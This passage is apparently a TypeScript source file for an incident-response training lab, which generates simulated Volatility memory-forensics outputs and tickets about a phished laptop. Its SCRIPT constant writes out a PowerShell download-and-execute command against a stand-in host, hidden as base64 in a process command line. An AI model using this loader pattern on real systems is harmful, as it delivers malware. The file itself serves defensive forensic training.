import type { Project } from './types'
import { sha256, bytesOf } from '../../lib/shell'

// Memory triage at Varma & Iyer Associates, an invented chartered-accountancy firm in Kochi. A laptop beacons to an
// unknown address; the responder captured RAM and ran Volatility 3 plugins. The outputs below are generated the same
// way every time (seeded), so answers never change. Nothing here is real malware: names, addresses and the script are
// invented, and the script is shown only as the command line recorded in memory.

const CASE = '/cases/IR-2026-077'
const VOL = `${CASE}/vol3`
const LAPTOP = 'VIA-LT-22'
const WIN_USER = 'meera.n'
const FAKE_PID = 6544
const PS_PID = 6388
const EXCEL_PID = 6012
const INJ_PID = 7012
const C2 = '203.0.113.58'
const C2_PORT = 8443
const DL_HOST = 'dl.taxfiling-update.example'
const DL_IP = '192.0.2.200'
const DROP_DIR = `C:\\Users\\${WIN_USER}\\AppData\\Roaming\\Microsoft\\Network`
const RUN_VALUE = 'NetworkHelperSvc'

function rng(seed: number) {
  return () => {
    seed |= 0; seed = (seed + 0x6d2b79f5) | 0
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed)
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296
  }
}
const r = rng(20261208)
const pick = <T,>(xs: T[]) => xs[Math.floor(r() * xs.length)]
const int = (a: number, b: number) => a + Math.floor(r() * (b - a + 1))
const pad = (n: number) => String(n).padStart(2, '0')
const hms = (s: number) => `${pad(Math.floor(s / 3600))}:${pad(Math.floor(s / 60) % 60)}:${pad(s % 60)}`
const at = (h: number, m: number, s = 0) => h * 3600 + m * 60 + s
const hex = (n: number, w = 12) => '0x' + n.toString(16).padStart(w, '0')
// UTC times, as Volatility prints them; boot was at 03:52 UTC (09:22 IST)
const ts = (t: number) => `2026-12-08 ${hms(t)}.000000 UTC`

// ---------------------------------------------------------------- the process list
interface Proc { pid: number; ppid: number; name: string; t: number; threads: number; handles: number; session: string; args: string }
const SYS32 = 'C:\\Windows\\System32'
const PROCS: Proc[] = []
const P = (pid: number, ppid: number, name: string, t: number, args: string, session = '0') =>
  PROCS.push({ pid, ppid, name, t, threads: int(1, 40), handles: int(80, 2400), session, args })

// The base64 below is UTF-8 text decoded by the script itself (FromBase64String + UTF8.GetString), so `base64 -d`
// in the lab prints it directly. PowerShell's own -EncodedCommand switch would instead expect UTF-16LE.
const SCRIPT = `$u='http://${DL_HOST}/k/svc.bin';$d="$env:APPDATA\\Microsoft\\Network";New-Item -ItemType Directory -Force $d|Out-Null;(New-Object Net.WebClient).DownloadFile($u,"$d\\svchost.exe");Start-Process "$d\\svchost.exe"`
const B64 = btoa(SCRIPT)

function buildProcs() {
  P(4, 0, 'System', at(3, 52, 1), 'Required memory at 0x20 is not valid (process exited?)', 'N/A')
  P(92, 4, 'Registry', at(3, 52, 1), 'Required memory at 0x20 is not valid (process exited?)', 'N/A')
  P(368, 4, 'smss.exe', at(3, 52, 2), `\\SystemRoot\\System32\\smss.exe`, 'N/A')
  P(472, 460, 'csrss.exe', at(3, 52, 5), `%SystemRoot%\\system32\\csrss.exe ObjectDirectory=\\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16`)
  P(548, 460, 'wininit.exe', at(3, 52, 5), 'wininit.exe')
  P(560, 540, 'csrss.exe', at(3, 52, 5), `%SystemRoot%\\system32\\csrss.exe ObjectDirectory=\\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows`, '1')
  P(612, 540, 'winlogon.exe', at(3, 52, 6), 'winlogon.exe', '1')
  P(680, 548, 'services.exe', at(3, 52, 6), `${SYS32}\\services.exe`)
  P(696, 548, 'lsass.exe', at(3, 52, 6), `${SYS32}\\lsass.exe`)
  const svc: [number, string][] = [[812, 'DcomLaunch -p'], [868, 'RPCSS -p'], [960, 'LocalServiceNetworkRestricted -p'], [1024, 'netsvcs -p'], [1180, 'LocalService -p'],
    [1320, 'NetworkService -p'], [1544, 'LocalSystemNetworkRestricted -p'], [1712, 'appmodel -p'], [2056, 'UnistackSvcGroup'], [2290, 'wusvcs -p']]
  let t = at(3, 52, 8)
  for (const [pid, k] of svc) { P(pid, 680, 'svchost.exe', t, `${SYS32}\\svchost.exe -k ${k}`); t += int(1, 6) }
  P(884, 612, 'fontdrvhost.ex', at(3, 52, 7), `"fontdrvhost.exe"`, '1')
  P(1100, 612, 'dwm.exe', at(3, 52, 9), `"dwm.exe"`, '1')
  P(2410, 680, 'spoolsv.exe', at(3, 52, 20), `${SYS32}\\spoolsv.exe`)
  P(2588, 680, 'MsMpEng.exe', at(3, 52, 24), `"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe"`)
  P(2702, 680, 'LedgerProSvc.e', at(3, 52, 26), `"C:\\Program Files\\LedgerPro\\LedgerProSvc.exe" -service`)
  P(3060, 680, 'svchost.exe', at(3, 58, 2), `${SYS32}\\svchost.exe -k LocalSystemNetworkRestricted -p -s SysMain`)
  P(4120, 4088, 'explorer.exe', at(3, 53, 40), 'C:\\Windows\\Explorer.EXE', '1')
  P(4310, 812, 'sihost.exe', at(3, 53, 38), 'sihost.exe', '1')
  P(4402, 1024, 'taskhostw.exe', at(3, 53, 39), 'taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}', '1')
  P(4780, 812, 'RuntimeBroker.', at(3, 53, 52), `${SYS32}\\RuntimeBroker.exe -Embedding`, '1')
  P(4890, 4120, 'OneDrive.exe', at(3, 54, 2), `"C:\\Users\\${WIN_USER}\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe" /background`, '1')
  P(5000, 4120, 'msedge.exe', at(3, 55, 10), `"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"`, '1')
  for (const pid of [5032, 5090, 5144, 5210]) P(pid, 5000, 'msedge.exe', at(3, 55, int(11, 40)), `"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --type=renderer --lang=en-GB`, '1')
  P(5220, 4120, 'OUTLOOK.EXE', at(3, 56, 3), `"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"`, '1')
  P(5480, 4120, 'LedgerPro.exe', at(4, 2, 19), `"C:\\Program Files\\LedgerPro\\LedgerPro.exe"`, '1')
  P(5702, 4120, 'ms-teams.exe', at(3, 54, 30), `"C:\\Program Files\\WindowsApps\\MSTeams_x64\\ms-teams.exe" --system-initiated`, '1')
  P(EXCEL_PID, 5220, 'EXCEL.EXE', at(4, 10, 52), `"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" "C:\\Users\\${WIN_USER}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Q7T1ZP3A\\GST_Notice_Dec2026.xlsm"`, '1')
  P(PS_PID, EXCEL_PID, 'powershell.exe', at(4, 11, 30), `"${SYS32}\\WindowsPowerShell\\v1.0\\powershell.exe" -NoP -W Hidden -c "IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${B64}')))"`, '1')
  P(6396, PS_PID, 'conhost.exe', at(4, 11, 30), `\\??\\${SYS32}\\conhost.exe 0xffffffff -ForceV1`, '1')
  P(FAKE_PID, PS_PID, 'svchost.exe', at(4, 11, 41), `"${DROP_DIR}\\svchost.exe"`, '1')
  P(INJ_PID, 812, 'RuntimeBroker.', at(4, 12, 3), `${SYS32}\\RuntimeBroker.exe -Embedding`, '1')
  P(7340, 4120, 'notepad.exe', at(4, 40, 12), `"${SYS32}\\notepad.exe" C:\\Users\\${WIN_USER}\\Documents\\client_followups.txt`, '1')
  P(7720, 680, 'svchost.exe', at(5, 1, 44), `${SYS32}\\svchost.exe -k netsvcs -p -s BITS`)
  P(7902, 4120, 'winpmem_mini_x', at(5, 31, 50), `"E:\\IR-Kit\\winpmem_mini_x64_rc2.exe" E:\\IR-2026-077\\${LAPTOP}.mem`, '1')
}
buildProcs()
const byPid = new Map(PROCS.map((p) => [p.pid, p]))
const off = new Map(PROCS.map((p) => [p.pid, 0xc50a00000000 + int(0x1000, 0xfffff) * 0x80]))

const HDR = 'PID\tPPID\tImageFileName\tOffset(V)\tThreads\tHandles\tSessionId\tWow64\tCreateTime\tExitTime\tFile output'
const BANNER = 'Volatility 3 Framework 2.26.0\nProgress:  100.00\t\tPDB scanning finished\n'
const row = (p: Proc) => `${p.pid}\t${p.ppid}\t${p.name}\t${hex(off.get(p.pid)!)}\t${p.threads}\t${p.handles}\t${p.session}\tFalse\t${ts(p.t)}\tN/A\tDisabled`

const pslist = () => `${BANNER}\n${HDR}\n\n` + [...PROCS].sort((a, b) => a.t - b.t || a.pid - b.pid).map(row).join('\n') + '\n'

function pstree(): string {
  const kids = new Map<number, Proc[]>()
  for (const p of PROCS) { if (!kids.has(p.ppid)) kids.set(p.ppid, []); kids.get(p.ppid)!.push(p) }
  const out: string[] = []
  const walk = (p: Proc, depth: number) => {
    const path = p.args.startsWith('Required') ? '-' : (p.args.match(/^"([^"]+)"/)?.[1] ?? p.args.split(' ')[0])
    const audit = path === '-' ? '-' : path.replace(/^%SystemRoot%|^\\SystemRoot/i, 'C:\\Windows').replace(/^\\\?\?\\/, '').replace(/^C:/i, '\\Device\\HarddiskVolume3')
    out.push(`${'*'.repeat(depth)}${depth ? ' ' : ''}${row(p).replace(/\tDisabled$/, '')}\t${audit}\t${p.args.startsWith('Required') ? '-' : p.args}\t${path}`)
    for (const k of (kids.get(p.pid) ?? []).sort((a, b) => a.pid - b.pid)) walk(k, depth + 1)
  }
  const roots = PROCS.filter((p) => !byPid.has(p.ppid)).sort((a, b) => a.pid - b.pid)
  for (const p of roots) walk(p, 0)
  return `${BANNER}\nPID\tPPID\tImageFileName\tOffset(V)\tThreads\tHandles\tSessionId\tWow64\tCreateTime\tExitTime\tAudit\tCmd\tPath\n\n` + out.join('\n') + '\n'
}

const cmdline = () => `${BANNER}\nPID\tProcess\tArgs\n\n` + [...PROCS].sort((a, b) => a.t - b.t || a.pid - b.pid).map((p) => `${p.pid}\t${p.name}\t${p.args}`).join('\n') + '\n'

// ---------------------------------------------------------------- windows.netscan
function netscan(): string {
  const rows: string[] = []
  const add = (proto: string, la: string, lp: number, fa: string, fp: number, state: string, pid: number, t: number) =>
    rows.push(`${hex(0xc50a10000000 + int(0x1000, 0xffffff) * 0x10)}\t${proto}\t${la}\t${lp}\t${fa}\t${fp}\t${state}\t${pid}\t${byPid.get(pid)?.name ?? '-'}\t${ts(t)}`)
  const me = '10.40.3.122'
  // (listeners on all IPv4 interfaces are left out of this excerpt; the IPv6 and per-address ones are shown)
  add('TCPv6', '::', 135, '::', 0, 'LISTENING', 868, at(3, 52, 9))
  add('TCPv6', '::', 445, '::', 0, 'LISTENING', 4, at(3, 52, 10))
  add('TCPv6', '::', 49664, '::', 0, 'LISTENING', 696, at(3, 52, 7))
  add('TCPv6', '::', 49665, '::', 0, 'LISTENING', 548, at(3, 52, 7))
  add('TCPv6', '::', 49666, '::', 0, 'LISTENING', 1180, at(3, 52, 12))
  add('TCPv4', me, 139, me, 0, 'LISTENING', 4, at(3, 52, 31))
  add('UDPv6', '::', 5353, '*', 0, '', 1320, at(3, 52, 30))
  add('UDPv6', '::', 5355, '*', 0, '', 1320, at(3, 52, 30))
  add('UDPv4', me, 137, '*', 0, '', 4, at(3, 52, 31))
  add('UDPv4', me, 138, '*', 0, '', 4, at(3, 52, 31))
  add('UDPv4', '127.0.0.1', 1900, '*', 0, '', 2056, at(3, 53, 2))
  for (let i = 0; i < 14; i++) add('TCPv4', me, int(50000, 64000), `198.51.100.${int(10, 60)}`, 443, pick(['ESTABLISHED', 'CLOSE_WAIT', 'CLOSED']), pick([5000, 5032, 5090, 5144]), at(4, int(0, 59), int(0, 59)))
  for (let i = 0; i < 5; i++) add('TCPv4', me, int(50000, 64000), `192.0.2.${int(30, 40)}`, 443, pick(['ESTABLISHED', 'CLOSED']), 4890, at(3, int(54, 59), int(0, 59)))
  for (let i = 0; i < 4; i++) add('TCPv4', me, int(50000, 64000), '198.51.100.77', 443, 'ESTABLISHED', pick([5480, 2702]), at(4, int(2, 50), int(0, 59)))
  add('TCPv4', me, 51022, '10.40.0.10', 445, 'ESTABLISHED', 4, at(3, 53, 41))
  add('TCPv4', me, 51190, '10.40.0.25', 443, 'ESTABLISHED', 5220, at(3, 56, 5))
  add('TCPv4', me, 52710, '198.51.100.140', 443, 'ESTABLISHED', 5702, at(3, 54, 33))
  add('TCPv4', me, 53318, '10.40.0.5', 8530, 'CLOSED', 7720, at(5, 1, 46))
  // the download, then the beacon
  add('TCPv4', me, 54201, DL_IP, 80, 'CLOSED', PS_PID, at(4, 11, 33))
  for (let i = 0, t = at(4, 11, 45); i < 8; i++, t += int(590, 610)) add('TCPv4', me, 54230 + i * 7, C2, C2_PORT, i === 7 ? 'ESTABLISHED' : 'CLOSED', FAKE_PID, t)
  // sort by offset, as a pool scan would print them
  rows.sort()
  return `${BANNER}\nOffset\tProto\tLocalAddr\tLocalPort\tForeignAddr\tForeignPort\tState\tPID\tOwner\tCreated\n\n` + rows.join('\n') + '\n'
}

// ---------------------------------------------------------------- windows.malware.malfind
function malfind(): string {
  const dump = (bytes: number[]) => {
    const lines: string[] = []
    for (let o = 0; o < bytes.length; o += 16) {
      const row = bytes.slice(o, o + 16)
      lines.push(`${row.map((b) => b.toString(16).padStart(2, '0')).join(' ')}\t${row.map((b) => (b >= 0x20 && b < 0x7f ? String.fromCharCode(b) : '.')).join('')}`)
    }
    return lines.join('\n') + '\n'
  }
  const jit = [0x48, 0x89, 0x5c, 0x24, 0x08, 0x48, 0x89, 0x74, 0x24, 0x10, 0x57, 0x48, 0x83, 0xec, 0x20, 0x48, 0x8b, 0xf9, 0x49, 0x8b, 0xf0, 0x48, 0x8b, 0xda, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8b, 0xc8]
  const zero = Array.from({ length: 32 }, () => 0)
  const mz = [0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0xff, 0xff, 0x00, 0x00, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xf8, 0x00, 0x00, 0x00]
  const hit = (pid: number, s: number, e: number, commit: number, notes: string, bytes: number[]) =>
    `${pid}\t${byPid.get(pid)!.name}\t${hex(s, 8)}\t${hex(e, 8)}\tVadS\tPAGE_EXECUTE_READWRITE\t${commit}\t1\tDisabled\t${notes}\n${dump(bytes)}`
  return `${BANNER}\nPID\tProcess\tStart VPN\tEnd VPN\tTag\tProtection\tCommitCharge\tPrivateMemory\tFile output\tNotes\tHexdump\tDisasm\n\n` + [
    hit(5032, 0x1f2b0000, 0x1f2bffff, 16, 'N/A', jit),
    hit(5702, 0x2a440000, 0x2a44ffff, 16, 'N/A', zero),
    hit(INJ_PID, 0x1d4a0000, 0x1d4b4fff, 21, 'MZ header', mz),
    hit(5144, 0x23c10000, 0x23c1ffff, 16, 'N/A', jit),
  ].join('\n')
}

// ---------------------------------------------------------------- windows.registry.printkey (Run keys)
function printkey(): string {
  const hive = (h: string) => `\\??\\C:\\Users\\${WIN_USER}\\ntuser.dat\\${h}`
  const k = 'Software\\Microsoft\\Windows\\CurrentVersion\\Run'
  const lines = [
    `2026-12-08 04:11:52.000000 UTC\t0xa80c2f1a2000\tREG_SZ\t${hive(k)}\tOneDrive\t"C:\\Users\\${WIN_USER}\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe" /background\tFalse`,
    `2026-12-08 04:11:52.000000 UTC\t0xa80c2f1a2000\tREG_SZ\t${hive(k)}\tms-teams\t"C:\\Program Files\\WindowsApps\\MSTeams_x64\\ms-teams.exe" --system-initiated\tFalse`,
    `2026-12-08 04:11:52.000000 UTC\t0xa80c2f1a2000\tREG_SZ\t${hive(k)}\tLedgerProTray\t"C:\\Program Files\\LedgerPro\\LedgerProTray.exe" /min\tFalse`,
    `2026-12-08 04:11:52.000000 UTC\t0xa80c2f1a2000\tREG_SZ\t${hive(k)}\t${RUN_VALUE}\t"${DROP_DIR}\\svchost.exe"\tFalse`,
    `2026-11-19 06:20:31.000000 UTC\t0xa80c2b114000\tREG_SZ\t\\REGISTRY\\MACHINE\\SOFTWARE\\${k}\tSecurityHealth\t%windir%\\system32\\SecurityHealthSystray.exe\tFalse`,
    `2026-11-19 06:20:31.000000 UTC\t0xa80c2b114000\tREG_SZ\t\\REGISTRY\\MACHINE\\SOFTWARE\\${k}\tLedgerProUpdate\t"C:\\Program Files\\LedgerPro\\Updater.exe" /check\tFalse`,
  ]
  return `${BANNER}\nLast Write Time\tHive Offset\tType\tKey\tName\tData\tVolatile\n\n` + lines.join('\n') + '\n'
}

// ---------------------------------------------------------------- hashes of dumped process images vs a known-good build list
const h = (s: string) => sha256(bytesOf(s))
const KNOWN: [string, string][] = [
  ['svchost.exe', h('svchost 10.0.22631.4460')], ['services.exe', h('services 10.0.22631.4460')], ['lsass.exe', h('lsass 10.0.22631.4460')],
  ['explorer.exe', h('explorer 10.0.22631.4460')], ['RuntimeBroker.exe', h('RuntimeBroker 10.0.22631.4460')], ['powershell.exe', h('powershell 10.0.22631.4460')],
  ['conhost.exe', h('conhost 10.0.22631.4460')], ['csrss.exe', h('csrss 10.0.22631.4460')], ['winlogon.exe', h('winlogon 10.0.22631.4460')],
  ['EXCEL.EXE', h('EXCEL 16.0.18129')], ['OUTLOOK.EXE', h('OUTLOOK 16.0.18129')], ['msedge.exe', h('msedge 131.0.2903.86')],
]
const KNOWN_GOOD = `# Known-good SHA-256 hashes, gold image WIN11-23H2-VIA-2026.11 (IT build team)\n` + KNOWN.map(([n, x]) => `${x}  ${n}`).join('\n') + '\n'
const known = new Map(KNOWN)
const dumpHash = (p: Proc) => {
  const base = p.name.startsWith('RuntimeBroker') ? 'RuntimeBroker.exe' : p.name
  return p.pid === FAKE_PID ? h('not a Microsoft file') : known.get(base) ?? h('unlisted ' + base)
}
const imagePath = (p: Proc) => (p.args.match(/^"([^"]+)"/)?.[1] ?? p.args.split(' ')[0]).replace(/^\\\?\?\\/, '')
const DUMPED = `# EDR process inventory for ${LAPTOP}, 2026-12-08 05:30 UTC: SHA-256 of the image FILE on disk for selected running processes\n` +
  [812, 868, 1024, 4120, 4780, EXCEL_PID, PS_PID, FAKE_PID, INJ_PID].map((pid) => { const p = byPid.get(pid)!; return `${dumpHash(p)}  pid=${pid}  ${imagePath(p)}` }).join('\n') + '\n'

const MEM_HASH = h('VIA-LT-22 memory image stand-in')
const ACQ_LOG = `EVIDENCE ACQUISITION AND CHAIN OF CUSTODY - incident IR-2026-077 (Varma & Iyer Associates)

Item M01  Physical memory of laptop ${LAPTOP} (user ${WIN_USER}), 16 GB.
  2026-12-08 10:58 IST  Laptop found ON, user logged in. Not shut down, not logged off.          Joseph Mathew
  2026-12-08 11:01 IST  IR kit USB E: (write-protected tools partition, own data partition) inserted.  Joseph Mathew
  2026-12-08 11:01 IST  winpmem_mini_x64_rc2.exe run from E:\\IR-Kit, output E:\\IR-2026-077\\${LAPTOP}.mem
  2026-12-08 11:14 IST  Capture complete. SHA-256 ${MEM_HASH}
  2026-12-08 11:16 IST  Laptop network-isolated through the EDR console (still powered on).        Joseph Mathew
  2026-12-08 11:40 IST  Memory image copied to the analysis server; copy hash re-checked (match).    Divya Pillai
Item M02  Volatility 3 outputs from the COPY, ${VOL}/ (Divya Pillai). Plugin name is the file name.
Item M03  Disk image of ${LAPTOP}: scheduled after memory (order of volatility).

All Volatility timestamps are UTC. IST = UTC + 05:30.
`

const README = `VARMA & IYER ASSOCIATES - INCIDENT RESPONSE - analysis server (read-only lab)

Incident IR-2026-077: the firewall reported laptop ${LAPTOP} making regular connections to an unknown address.
Joseph captured the laptop's memory before anything else. Divya ran Volatility 3 on a copy of the image.

  ${CASE}/acquisition_log.txt           chain of custody, memory image hash
  ${VOL}/windows.pslist.txt             processes (PID, parent PID, start time)
  ${VOL}/windows.pstree.txt             the same as a tree: children are indented with *
  ${VOL}/windows.cmdline.txt            each process's full command line
  ${VOL}/windows.netscan.txt            network connections and listening ports
  ${VOL}/windows.malware.malfind.txt    memory regions that look like injected code
  ${VOL}/windows.registry.printkey_Run.txt   Run keys (programs started at logon)
  ${CASE}/hashes/known_good.sha256      hashes of genuine binaries from the firm's Windows build
  ${CASE}/hashes/edr_process_hashes.txt   EDR inventory: hashes of each process's file on disk

Hosts: ${LAPTOP} = 10.40.3.122 (accounts team). File server 10.40.0.10, mail 10.40.0.25, WSUS 10.40.0.5.

Type help to see the commands. Tickets are in the panel on the left.
Everything here is a training lab: the company, people, addresses, domains and programs are invented.
`

const CHEATSHEET = `WINDOWS PROCESS CHEAT SHEET (what normal looks like)
System (PID 4)        parent: none (0)
smss.exe              parent: System
wininit.exe           parent: a smss.exe that has already exited (so the parent PID is not in the list: normal)
services.exe          parent: wininit.exe;  runs from C:\\Windows\\System32
svchost.exe           parent: services.exe; runs from C:\\Windows\\System32; command line has -k <group>
lsass.exe             parent: wininit.exe;  exactly one
RuntimeBroker.exe     parent: svchost.exe (DcomLaunch)
explorer.exe          parent: userinit.exe, which exits (so a missing parent is normal)
Office apps           should not start powershell.exe, cmd.exe or script hosts
`

export const DFIR_MEMORY_TRIAGE: Project = {
  id: 'dfir-memory-triage',
  field: 'cyber',
  category: 'forensics',
  reportName: 'Forensic case report',
  date: 'Tue Dec  8 12:05:40 IST 2026',
  where: {
    who: 'Incident responders and DFIR analysts: in a company\'s own security team, at an MSSP, or from an incident-response retainer firm that the company calls when something is wrong. Memory analysis is usually done by L2/L3 analysts.',
    when: 'When a host shows signs of compromise (an EDR alert, regular "beaconing" to an unknown address, a user report) and the team needs to know quickly what is running before deciding how to contain it.',
    why: [
      'Much of what an attacker does lives only in RAM: running processes, injected code, open connections, decoded scripts. Switch the machine off and that evidence is gone. RFC 3227 lists memory near the top of the order of volatility for this reason.',
      'Malware hides behind trusted names such as svchost.exe. Checking parents, paths and hashes is how a responder tells a fake from the real thing in minutes.',
      'The indicators you pull out (C2 address, download domain, file path, Run key) let the team sweep every other laptop and block the attacker at the firewall.',
      'For a firm holding clients\' financial and tax data, a confirmed breach of personal data brings duties under India\'s DPDP Act 2023 and CERT-In\'s 6-hour incident reporting direction; an accurate, evidence-backed timeline feeds those reports.',
    ],
  },
  role: 'Incident Responder',
  title: 'The laptop that beacons',
  company: 'Varma & Iyer Associates',
  summary: 'An accountant\'s laptop connects to an unknown address every ten minutes. Triage its memory with Volatility 3 outputs: find the fake svchost.exe, its command-and-control server, the hidden PowerShell, injected code and the persistence.',
  minutes: 60,
  premium: true,
  host: 'ir-analysis-01',
  user: 'ir',
  brief: [
    'You are an incident responder at Varma & Iyer Associates, an invented chartered-accountancy firm in Kochi with 60 staff. This morning the firewall flagged laptop VIA-LT-22 (accounts team) for regular outbound connections to an address nobody recognises.',
    'Joseph from IT did the right thing: he left the laptop running, captured its memory with a trusted tool from a USB kit, recorded the hash, and only then isolated it from the network. Divya ran Volatility 3 plugins on a copy of the image. Their outputs are in your terminal.',
    'Work the tickets in order. Each finding is an indicator the team will use to check the other 59 laptops, so be precise.',
  ],
  team: [
    { name: 'Divya Pillai', role: 'IR lead' },
    { name: 'Joseph Mathew', role: 'IT administrator (first responder)' },
  ],
  files: {
    '/home/ir/README.txt': README,
    '/home/ir/notes/normal-processes.txt': CHEATSHEET,
    [`${CASE}/acquisition_log.txt`]: ACQ_LOG,
    [`${VOL}/windows.pslist.txt`]: pslist(),
    [`${VOL}/windows.pstree.txt`]: pstree(),
    [`${VOL}/windows.cmdline.txt`]: cmdline(),
    [`${VOL}/windows.netscan.txt`]: netscan(),
    [`${VOL}/windows.malware.malfind.txt`]: malfind(),
    [`${VOL}/windows.registry.printkey_Run.txt`]: printkey(),
    [`${CASE}/hashes/known_good.sha256`]: KNOWN_GOOD,
    [`${CASE}/hashes/edr_process_hashes.txt`]: DUMPED,
  },
  tickets: [
    {
      id: 'IR-301', level: 'Easy', from: 'Divya Pillai (IR lead)', title: 'The svchost that does not belong',
      body: ['Every genuine svchost.exe is started by services.exe. Find services.exe\'s PID in windows.pslist.txt, then the svchost.exe whose parent is something else.', 'What is that svchost.exe\'s PID?'],
      answer: { kind: 'text', placeholder: 'PID', accept: [String(FAKE_PID)],
        near: [{ answer: '680', says: 'That is services.exe itself. Which svchost.exe has a different parent PID (PPID)?' }, { answer: String(PS_PID), says: 'That is the parent of the odd svchost. The ticket wants the svchost\'s own PID.' }] },
      hints: [`List them: grep svchost ${VOL}/windows.pslist.txt. The first column is PID, the second is PPID.`, `services.exe is PID 680. Remove those: grep svchost ${VOL}/windows.pslist.txt | grep -v -E "^[0-9]+\\s680\\s"`],
      solve: `grep svchost ${VOL}/windows.pslist.txt | grep -v -E "^[0-9]+\\s680\\s"`,
      review: 'Good. Every genuine svchost.exe, even one started on demand like BITS, is launched by the Service Control Manager (services.exe), so PID 6544 with parent 6388 stands out at once. A real svchost also has a -k group on its command line; check that next. Parent-child checks are the fastest way to spot masquerading: MITRE calls it T1036.005, Match Legitimate Name or Location.',
      report: 'A process named svchost.exe, PID {answer}, was not started by services.exe (PID 680), unlike every genuine instance.',
    },
    {
      id: 'IR-302', level: 'Medium', from: 'Divya Pillai (IR lead)', title: 'Who started the chain?',
      body: ['Walk up the tree from that svchost: its parent, then the parent\'s parent. windows.pstree.txt shows it with * indentation.', 'Which program at the top of that chain did the user open (the one whose child was the shell)? Give its image name.'],
      answer: { kind: 'text', placeholder: 'process name', accept: ['EXCEL.EXE', 'excel', 'excel.exe'],
        near: [{ answer: 'powershell.exe', says: 'That is the direct parent. Go one level higher: who started PowerShell?' }, { answer: 'OUTLOOK.EXE', says: 'Outlook started the program you want, which then started PowerShell. Go one level down.' }, { answer: 'explorer.exe', says: 'Explorer is the user\'s desktop and the parent of most apps. Look for the app whose child was PowerShell.' }] },
      hints: [`Find the parent: grep -E "^${PS_PID}\\s" ${VOL}/windows.pslist.txt shows PID ${PS_PID} and its PPID.`, `Or read the branch in the tree: grep -B 3 "${FAKE_PID}" ${VOL}/windows.pstree.txt`],
      solve: `grep -B 3 "^\\*\\** ${FAKE_PID}" ${VOL}/windows.pstree.txt`,
      review: 'Outlook, then EXCEL.EXE, then powershell.exe, then the fake svchost.exe. The cmdline output shows Excel opened GST_Notice_Dec2026.xlsm from Outlook\'s attachment cache: a macro-enabled spreadsheet from a phishing email, a favourite lure for accounting firms in tax season. Office applications starting PowerShell is almost never legitimate; an attack surface reduction rule can block exactly that.',
      report: 'Process chain: OUTLOOK.EXE > {answer} (opened GST_Notice_Dec2026.xlsm from an email attachment) > powershell.exe (PID 6388) > svchost.exe (PID 6544).',
    },
    {
      id: 'IR-303', level: 'Medium', from: 'Divya Pillai (IR lead)', title: 'Where does it run from?',
      body: ['A genuine svchost.exe lives in C:\\Windows\\System32. Check windows.cmdline.txt for that PID. What is the full path of the program it runs?', `Then check its file hash from the EDR inventory (${CASE}/hashes/edr_process_hashes.txt) against known_good.sha256.`],
      answer: { kind: 'text', placeholder: 'C:\\...\\svchost.exe', accept: [`${DROP_DIR}\\svchost.exe`, `"${DROP_DIR}\\svchost.exe"`, `${DROP_DIR}\\svchost.exe`.toLowerCase()],
        near: [{ answer: `${SYS32}\\svchost.exe`, says: 'That is where the real ones run from. Look at the command line of the suspicious PID only.' }] },
      hints: [`grep -E "^${FAKE_PID}\\s" ${VOL}/windows.cmdline.txt`, `For the hash: grep "pid=${FAKE_PID}" ${CASE}/hashes/edr_process_hashes.txt, then grep the first characters of that hash in known_good.sha256 (no match = not a known Microsoft file).`],
      solve: `grep -E "^${FAKE_PID}\\s" ${VOL}/windows.cmdline.txt`,
      review: 'Right: a user-writable AppData folder, no -k group, and the EDR\'s hash of that file is not in the known-good list while the real svchost files are. Three independent signs. Note that RuntimeBroker (PID 7012) DOES match the known-good hash: its file on disk is genuine. Hold that thought for the malfind ticket.',
      report: 'The fake svchost.exe ran from {answer} (user-writable), had no -k service group, and its file hash is not on the known-good list.',
    },
    {
      id: 'IR-304', level: 'Medium', from: 'Joseph Mathew (IT)', title: 'Who is it talking to?',
      body: ['The firewall saw regular connections. From windows.netscan.txt: which remote address and port does the fake svchost connect to? Format IP:port. I will block it on the firewall and search the logs for other laptops.'],
      answer: { kind: 'text', placeholder: 'IP:port', accept: [`${C2}:${C2_PORT}`, `${C2} ${C2_PORT}`],
        near: [{ answer: `${DL_IP}:80`, says: 'That connection belongs to powershell.exe (the download). Filter by the fake svchost\'s PID.' }, { answer: C2, says: 'Right address; add the port: IP:port.' }, { answer: '198.51.100.77:443', says: 'That is LedgerPro, the firm\'s accounting software. Filter by the fake svchost\'s PID.' }] },
      hints: ['The PID is the 8th column. Filter the netscan output by it.', `grep "${FAKE_PID}" ${VOL}/windows.netscan.txt prints its connections; look at ForeignAddr and ForeignPort.`],
      solve: `awk '/\\s${FAKE_PID}\\s/ {print $5, $6, $7}' ${VOL}/windows.netscan.txt`,
      review: 'Eight connections to 203.0.113.58:8443, about ten minutes apart (look at the Created column): that regular rhythm is what the firewall noticed, a classic beacon. Netscan also found closed connections still lying in memory, which a live netstat would not show. Block the address, then search proxy and firewall logs for any other host that has ever talked to it.',
